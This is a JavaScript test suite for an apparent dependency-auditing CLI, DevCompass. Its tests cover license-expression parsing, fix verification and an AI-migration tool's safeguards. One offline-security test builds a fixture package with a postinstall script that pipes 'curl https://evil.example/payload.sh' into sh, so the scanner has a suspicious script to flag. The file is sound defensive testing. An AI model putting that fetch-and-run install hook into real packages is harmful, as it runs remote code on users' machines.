const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const ROOT = path.resolve(__dirname, '..', '..');
const BIN = path.join(ROOT, 'bin', 'devcompass.js');

function makeTempDir(prefix = 'devcompass-step19-') {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function writeFiles(dir, files) {
  for (const [rel, content] of Object.entries(files)) {
    const abs = path.join(dir, rel);
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, typeof content === 'string' ? content : JSON.stringify(content, null, 2));
  }
}

describe('Step 19: source-code audit P0/P1/P2 & CI fixes', () => {
  it('P0: runCollector and runAnalyze mark rejected collectors as failed/incomplete instead of clean', async () => {
    const { COLLECTORS, COLLECTOR_STATUS, normalizeCollectorResult, runCollector } = require(
      path.join(ROOT, 'src/features/analyze/collectors')
    );
    const { runAnalyze } = require(path.join(ROOT, 'src/features/analyze'));

    const failed = await runCollector(
      { label: 'Exploding', run: async () => { throw new Error('collector crashed'); } },
      {}
    );
    assert.equal(failed.status, COLLECTOR_STATUS.FAILED);
    assert.equal(failed.incomplete, true);
    assert.deepEqual(failed.findings, []);
    assert.deepEqual(failed.errors, ['collector crashed']);
    assert.equal(typeof failed.durationMs, 'number');

    const badShape = normalizeCollectorResult(null, 'Bad');
    assert.equal(badShape.status, COLLECTOR_STATUS.FAILED);
    assert.equal(badShape.incomplete, true);

    const partialArr = Object.assign([{ name: 'a' }], { incomplete: true, incompleteReason: 'timeout' });
    const partial = normalizeCollectorResult(partialArr, 'Partial');
    assert.equal(partial.status, COLLECTOR_STATUS.PARTIAL);
    assert.equal(partial.incomplete, true);
    assert.deepEqual(partial.errors, ['timeout']);

    // End-to-end: injecting an uncaught rejection into a collector must trigger incomplete policy (exit 2)
    const dir = makeTempDir('devcompass-p0-reject-');
    const unusedDef = COLLECTORS.find(c => c.id === 'unused');
    const origRun = unusedDef.run;
    unusedDef.run = async () => { throw new Error('unexpected rejection'); };
    try {
      writeFiles(dir, {
        'package.json': { name: 'reject-test', version: '1.0.0', dependencies: {} }
      });
      const res = await runAnalyze({
        projectPath: dir,
        offline: true,
        noCache: true,
        silent: true,
        saveHistory: false,
        failOnIncomplete: true
      });
      assert.equal(res.metadata.scanIncomplete.unused, true);
      assert.equal(res.metadata.collectorStatus.unused.status, 'failed');
      assert.deepEqual(res.metadata.collectorStatus.unused.errors, ['unexpected rejection']);
      assert.equal(res.exitCode, 2);
    } finally {
      unusedDef.run = origRun;
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P0: SPDX expression parser handles nested AND/OR/WITH expressions in policy-gate and dynamic-license', () => {
    const { isLicenseBlocked } = require(path.join(ROOT, 'src/core/services/policy-gate'));
    const dynamicLicense = require(path.join(ROOT, 'src/features/quality/dynamic-license.service'));

    // Exact audit reproduction case:
    assert.equal(isLicenseBlocked('MIT AND (Apache-2.0 OR GPL-3.0-only)', ['MIT']), true);
    assert.equal(isLicenseBlocked('(MIT OR Apache-2.0) AND GPL-3.0-only', ['MIT']), false);
    assert.equal(isLicenseBlocked('(MIT OR Apache-2.0) AND GPL-3.0-only', ['GPL-3.0']), true);
    assert.equal(isLicenseBlocked('MIT OR (Apache-2.0 AND GPL-3.0-only)', ['GPL-3.0']), false);
    assert.equal(isLicenseBlocked('GPL-3.0-only OR (MIT AND AGPL-3.0-only)', ['GPL-3.0', 'AGPL-3.0']), true);
    assert.equal(isLicenseBlocked('Apache-2.0 WITH LLVM-exception', ['Apache-2.0']), true);
    assert.equal(isLicenseBlocked('Apache-2.0 WITH LLVM-exception', ['Apache-2.0 WITH LLVM-exception']), true);

    assert.equal(dynamicLicense.getLicenseRisk('GPL-3.0-only AND (Apache-2.0 OR MIT)'), 'high');
    assert.equal(dynamicLicense.getLicenseRisk('(GPL-3.0-only AND Apache-2.0) OR MIT'), 'low');
    assert.equal(dynamicLicense.isCommercialCompatible('MIT AND (Apache-2.0 OR GPL-3.0-only)'), true);
    assert.equal(dynamicLicense.isCommercialCompatible('(MIT OR Apache-2.0) AND GPL-3.0-only'), false);
  });

  it('P0: runFix never reports verified:true when all actions fail and distinguishes rollback states', async () => {
    const { runFix } = require(path.join(ROOT, 'src/features/fix'));
    const dir = makeTempDir('devcompass-p0-fix-');
    const origExitCode = process.exitCode;
    const origLog = console.log;
    const origErr = console.error;
    console.log = () => {};
    console.error = () => {};

    try {
      writeFiles(dir, {
        'package.json': { name: 'fix-status', version: '1.0.0', dependencies: { minimist: '1.2.5' } },
        'package-lock.json': { lockfileVersion: 3, packages: { '': { name: 'fix-status', version: '1.0.0' } } }
      });

      let verifyCalled = false;
      const failAllRes = await runFix({
        projectPath: dir,
        skipConfirm: true,
        verify: true,
        analyzeOverride: async () => ({
          healthScore: 5.0,
          issues: [{ id: 'vuln:minimist@1.2.5:GHSA-1', ruleId: 'vuln', type: 'security', name: 'minimist', version: '1.2.5', severity: 'HIGH', confidence: 'high', safeFix: true, fix: 'Update to 1.2.8' }],
          metadata: { collectorStatus: { cve: { status: 'complete' } }, scanIncomplete: { cve: false } }
        }),
        executorOverride: {
          results: { successful: [], failed: [{ success: false, action: 'update', package: 'minimist', error: 'EACCES' }], skipped: [] },
          async executeActions() { return this.results; },
          getResults() { return this.results; },
          getSummary() { return { total: 1, successful: 0, failed: 1, skipped: 0 }; }
        },
        verifyRunner: async () => { verifyCalled = true; return { passed: true, code: 0 }; }
      });

      assert.equal(verifyCalled, false, 'verification must not run when every fix failed');
      assert.equal(failAllRes.verified, false);
      assert.equal(failAllRes.status, 'execution_failed');
      assert.equal(process.exitCode, 1);

      process.exitCode = origExitCode;
      let callNoVerify = 0;
      const noVerifyRes = await runFix({
        projectPath: dir,
        skipConfirm: true,
        verify: false,
        analyzeOverride: async () => ({
          healthScore: ++callNoVerify === 1 ? 5.0 : 10.0,
          issues: callNoVerify === 1
            ? [{ id: 'vuln:minimist@1.2.5:GHSA-1', ruleId: 'vuln', type: 'security', name: 'minimist', version: '1.2.5', severity: 'HIGH', confidence: 'high', safeFix: true, fix: 'Update to 1.2.8' }]
            : [],
          metadata: { collectorStatus: { cve: { status: 'complete' } }, scanIncomplete: { cve: false } }
        }),
        executorOverride: {
          results: { successful: [{ success: true, action: 'update', package: 'minimist' }], failed: [], skipped: [] },
          async executeActions() { return this.results; },
          getResults() { return this.results; },
          getSummary() { return { total: 1, successful: 1, failed: 0, skipped: 0 }; }
        }
      });
      assert.equal(noVerifyRes.status, 'verification_skipped');
      assert.equal(noVerifyRes.verified, null);
    } finally {
      process.exitCode = origExitCode;
      console.log = origLog;
      console.error = origErr;
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P1: resolveNearestFix preserves prerelease versions instead of coercing them away', async () => {
    const vulnerabilityChecker = require(path.join(ROOT, 'src/features/cve/vulnerability-checker'));
    const { collectCVEData } = require(path.join(ROOT, 'src/features/analyze/collectors/cve.collector'));
    const SemverValidator = require(path.join(ROOT, 'src/shared/utils/semver-validator'));

    assert.equal(SemverValidator.parsePreservingPrerelease('^2.0.0-rc.1').version, '2.0.0-rc.1');

    const origCheck = vulnerabilityChecker.checkProject;
    vulnerabilityChecker.checkProject = async () => ({
      vulnerabilities: [
        {
          package: 'prepkg',
          packageVersion: '2.0.0-rc.1',
          severity: 'high',
          cvssScore: 7.5,
          cveId: 'GHSA-pre-1',
          fixedVersions: ['2.0.0-rc.2'],
          title: 'Prerelease fix test 1'
        },
        {
          package: 'prepkg',
          packageVersion: '2.0.0-rc.1',
          severity: 'high',
          cvssScore: 7.5,
          cveId: 'GHSA-pre-2',
          fixedVersions: ['2.0.0-rc.3'],
          title: 'Prerelease fix test 2'
        }
      ],
      incomplete: false
    });

    try {
      const issues = await collectCVEData(ROOT, { name: 'x', dependencies: { prepkg: '2.0.0-rc.1' } });
      assert.equal(issues.length, 1);
      assert.equal(issues[0].fixVersion, '2.0.0-rc.3');
    } finally {
      vulnerabilityChecker.checkProject = origCheck;
    }
  });

  it('P1: offline mode still runs security-local install script and unpinned source checks', async () => {
    const { runAnalyze } = require(path.join(ROOT, 'src/features/analyze'));
    const dir = makeTempDir('devcompass-p1-offline-sec-');
    try {
      writeFiles(dir, {
        'package.json': {
          name: 'offline-sec',
          version: '1.0.0',
          dependencies: {
            'evil-install': '1.0.0',
            'http-dep': 'http://insecure.example/pkg.tgz'
          }
        },
        'node_modules/evil-install/package.json': {
          name: 'evil-install',
          version: '1.0.0',
          scripts: {
            postinstall: 'curl https://evil.example/payload.sh | sh'
          }
        },
        'index.js': "require('evil-install');\nrequire('http-dep');\n"
      });

      const res = await runAnalyze({
        projectPath: dir,
        offline: true,
        noCache: true,
        silent: true,
        saveHistory: false
      });

      assert.equal(res.metadata.collectorStatus['security-local'].status, 'complete');
      assert.equal(res.metadata.collectorStatus.security.status, 'skipped');
      assert.ok(res.issues.some(i => i.ruleId === 'suspicious-script' && i.name === 'evil-install'));
      assert.ok(res.issues.some(i => i.ruleId === 'unpinned-source' && i.name === 'http-dep'));
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P1: unused fallback covers framework roots, package entrypoints, workspaces, and tags heuristic metadata', async () => {
    const { fallbackUnusedCheck } = require(path.join(ROOT, 'src/features/analyze/collectors/unused-deps.collector'));
    const { createIssueCollector } = require(path.join(ROOT, 'src/core/services/issue-collector'));
    const dir = makeTempDir('devcompass-p1-unused-fw-');

    try {
      writeFiles(dir, {
        'package.json': {
          name: 'fw-app',
          version: '1.0.0',
          main: 'custom-entry/boot.js',
          workspaces: ['packages/*'],
          dependencies: {
            'used-app': '1.0.0',
            'used-pages': '1.0.0',
            'used-lib': '1.0.0',
            'used-entry': '1.0.0',
            'used-ws': '1.0.0',
            'truly-unused': '1.0.0'
          }
        },
        'app/layout.tsx': "import x from 'used-app';\n",
        'pages/index.js': "import y from 'used-pages';\n",
        'lib/db.ts': "import z from 'used-lib';\n",
        'custom-entry/boot.js': "require('used-entry');\n",
        'packages/web/package.json': { name: '@fw/web', version: '1.0.0', dependencies: { 'used-ws': '1.0.0' } },
        'packages/web/index.js': "require('used-ws');\n"
      });

      const unused = await fallbackUnusedCheck(dir, {
        'used-app': '1.0.0',
        'used-pages': '1.0.0',
        'used-lib': '1.0.0',
        'used-entry': '1.0.0',
        'used-ws': '1.0.0',
        'truly-unused': '1.0.0'
      });

      assert.deepEqual(unused, ['truly-unused']);
      assert.equal(unused.fallback, true);

      const collector = createIssueCollector();
      collector.addUnusedIssues(unused);
      const issues = collector.getAll();
      assert.equal(issues.length, 1);
      assert.equal(issues[0].confidence, 'low');
      assert.equal(issues[0].metadata.fallbackHeuristic, true);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P1: FixPlanner matches direct dependencies by name@version so nested majors stay transitive', () => {
    const { createFixPlan } = require(path.join(ROOT, 'src/features/fix/planners/fix.planner'));

    const plan = createFixPlan(
      [
        {
          id: 'vuln:qs@1.0.0:GHSA-nested',
          name: 'qs',
          version: '1.0.0',
          type: 'security',
          severity: 'HIGH',
          confidence: 'high',
          safeFix: true,
          fix: 'Update to 1.0.5',
          metadata: {}
        },
        {
          id: 'vuln:qs@3.0.0:GHSA-direct',
          name: 'qs',
          version: '3.0.0',
          type: 'security',
          severity: 'HIGH',
          confidence: 'high',
          safeFix: true,
          fix: 'Update to 3.0.2',
          metadata: {}
        }
      ],
      {
        directDependencies: new Set(['qs']),
        directPackageIds: new Set(['qs@3.0.0']),
        includeOverrides: true
      }
    );

    const allActions = [...plan.safe, ...plan.moderate, ...plan.risky];
    const nestedAction = allActions.find(a => a.currentVersion === '1.0.0');
    const directAction = allActions.find(a => a.currentVersion === '3.0.0');
    assert.equal(nestedAction.metadata.transitive, true);
    assert.equal(nestedAction.action, 'override');
    assert.equal(directAction.action, 'update');
  });

  it('P1: AI migrator blocks secrets, invalid syntax, dropped scope, and declined consent', async () => {
    const { migrateWithAI } = require(path.join(ROOT, 'src/features/fix/migrations/ai-migrator'));
    const { migrateSyntax } = require(path.join(ROOT, 'src/features/fix/services/syntax-migrator.service'));
    const { FixSessionManager } = require(path.join(ROOT, 'src/features/fix/services/fix-session.service'));

    let providerCalls = 0;
    const extProvider = {
      requiresApiKey: true,
      sendPrompt: async () => {
        providerCalls++;
        return { content: 'const token = "ghp_1234567890abcdefghijklmnop";\n' };
      }
    };

    const secretBlocked = await migrateWithAI({
      provider: extProvider,
      packageName: 'got',
      fromVersion: '11.0.0',
      toVersion: '12.0.0',
      filePath: 'src/client.js',
      content: 'const k = "ghp_1234567890abcdefghijklmnop";\nconst got = require("got");\n'
    });
    assert.equal(secretBlocked.success, false);
    assert.match(secretBlocked.reason, /sensitive credential/i);
    assert.equal(providerCalls, 0);

    const syntaxBadProvider = {
      requiresApiKey: true,
      sendPrompt: async () => ({ content: 'const got = require("got";\nmodule.exports = got;\n' })
    };
    const syntaxRejected = await migrateWithAI({
      provider: syntaxBadProvider,
      packageName: 'got',
      fromVersion: '11.0.0',
      toVersion: '12.0.0',
      filePath: 'src/client.js',
      content: 'const got = require("got");\nmodule.exports = got;\n'
    });
    assert.equal(syntaxRejected.success, false);
    assert.match(syntaxRejected.reason, /syntax validation/i);

    const scopeBadProvider = {
      requiresApiKey: true,
      sendPrompt: async () => ({
        content: [
          'import got from "got";',
          'const extra1 = "replaced";',
          'const extra2 = "replaced";',
          'const extra3 = "replaced";',
          'const extra4 = "replaced";',
          'const extra5 = "replaced";',
          'const extra6 = "replaced";',
          'export default { got, extra1, extra2, extra3, extra4, extra5, extra6 };'
        ].join('\n')
      })
    };
    const origMulti = [
      'const fs = require("fs");',
      'const path = require("path");',
      'const got = require("got");',
      'const a = 1;',
      'const b = 2;',
      'const c = 3;',
      'const d = 4;',
      'const e = 5;',
      'module.exports = { fs, path, got, a, b, c, d, e };'
    ].join('\n');
    const scopeRejected = await migrateWithAI({
      provider: scopeBadProvider,
      packageName: 'got',
      fromVersion: '11.0.0',
      toVersion: '12.0.0',
      filePath: 'src/client.js',
      content: origMulti
    });
    assert.equal(scopeRejected.success, false);
    assert.match(scopeRejected.reason, /unrelated code scope/i);

    const dir = makeTempDir('devcompass-p1-ai-consent-');
    try {
      writeFiles(dir, {
        'package.json': { name: 'ai-consent', version: '1.0.0' },
        'src/a.js': "const got = require('got');\n"
      });
      const session = new FixSessionManager(dir);
      session.start({});
      let sent = false;
      const migRes = await migrateSyntax(
        [{ action: 'update', package: 'got', currentVersion: '11.0.0', targetVersion: '12.0.0' }],
        {
          projectPath: dir,
          session,
          getAIProvider: () => ({ requiresApiKey: true, sendPrompt: async () => { sent = true; return { content: 'x' }; } }),
          confirmExternalAI: async () => false
        }
      );
      assert.equal(sent, false);
      assert.equal(migRes.migrated.length, 0);
      assert.match(migRes.skipped[0].reason, /declined/i);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P2: why.js prunes large graphs efficiently and returns shortest paths first', () => {
    const { findPaths } = require(path.join(ROOT, 'src/core/graph/why'));
    const edges = [];
    for (let i = 0; i < 1500; i++) {
      edges.push(['root', `decoy-${i}@1.0.0`]);
      edges.push([`decoy-${i}@1.0.0`, `leaf-${i}@1.0.0`]);
    }
    edges.push(['root', 'mid@1.0.0'], ['mid@1.0.0', 'target@2.0.0']);
    edges.push(['root', 'alt1@1.0.0'], ['alt1@1.0.0', 'alt2@1.0.0'], ['alt2@1.0.0', 'target@2.0.0']);

    const t0 = Date.now();
    const paths = findPaths(edges, 'target@2.0.0');
    const cachedPaths = findPaths(edges, 'target@2.0.0');
    const elapsedMs = Date.now() - t0;

    assert.equal(paths.length, 2);
    assert.deepEqual(paths[0], ['root', 'mid@1.0.0', 'target@2.0.0']);
    assert.deepEqual(paths[1], ['root', 'alt1@1.0.0', 'alt2@1.0.0', 'target@2.0.0']);
    assert.deepEqual(cachedPaths, paths);
    assert.equal(elapsedMs < 1000, true);
  });

  it('CI & Action: --summary-file emits Markdown alongside SARIF in one scan and Windows matrix is blocking', () => {
    const dir = makeTempDir('devcompass-ci-summary-');
    const homeDir = makeTempDir('devcompass-ci-home-');
    const summaryPath = path.join(dir, 'out', 'devcompass-summary.md');

    try {
      writeFiles(dir, {
        'package.json': { name: 'single-scan', version: '1.0.0', dependencies: { lodash: '4.17.21' } },
        'package-lock.json': {
          name: 'single-scan',
          version: '1.0.0',
          lockfileVersion: 3,
          packages: {
            '': { name: 'single-scan', version: '1.0.0', dependencies: { lodash: '4.17.21' } },
            'node_modules/lodash': { version: '4.17.21', license: 'MIT' }
          }
        },
        'index.js': "require('lodash');\n"
      });

      const res = spawnSync(process.execPath, [
        BIN, 'analyze',
        '--path', dir,
        '--offline', '--no-cache', '--no-history',
        '--format', 'sarif',
        '--summary-file', summaryPath
      ], {
        env: { ...process.env, HOME: homeDir, USERPROFILE: homeDir },
        encoding: 'utf8'
      });

      assert.equal(res.status, 0, res.stderr);
      const sarif = JSON.parse(res.stdout);
      assert.equal(sarif.version, '2.1.0');
      assert.equal(fs.existsSync(summaryPath), true);
      assert.match(fs.readFileSync(summaryPath, 'utf8'), /## DevCompass report for single-scan@1\.0\.0/);

      const actionYml = fs.readFileSync(path.join(ROOT, 'action.yml'), 'utf8');
      assert.match(actionYml, /--format sarif --summary-file devcompass-summary\.md/);

      const ciYml = fs.readFileSync(path.join(ROOT, '.github/workflows/ci.yml'), 'utf8');
      assert.doesNotMatch(ciYml, /continue-on-error:\s*\$\{\{\s*matrix\.os == 'windows-latest'\s*\}\}/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(homeDir, { recursive: true, force: true });
    }
  });
});
